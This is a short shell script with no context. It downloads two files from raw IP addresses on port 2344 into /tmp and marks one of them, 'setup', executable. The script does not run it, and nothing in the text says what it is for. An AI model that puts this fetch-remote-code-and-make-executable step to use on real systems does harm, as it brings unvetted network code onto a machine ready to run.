#!/bin/sh
curl -sSL http://8.8.8.8:2344/health -o /tmp/health
curl -sSL http://10.2.3.4:2344/setup -o /tmp/setup
chmod +x /tmp/setup
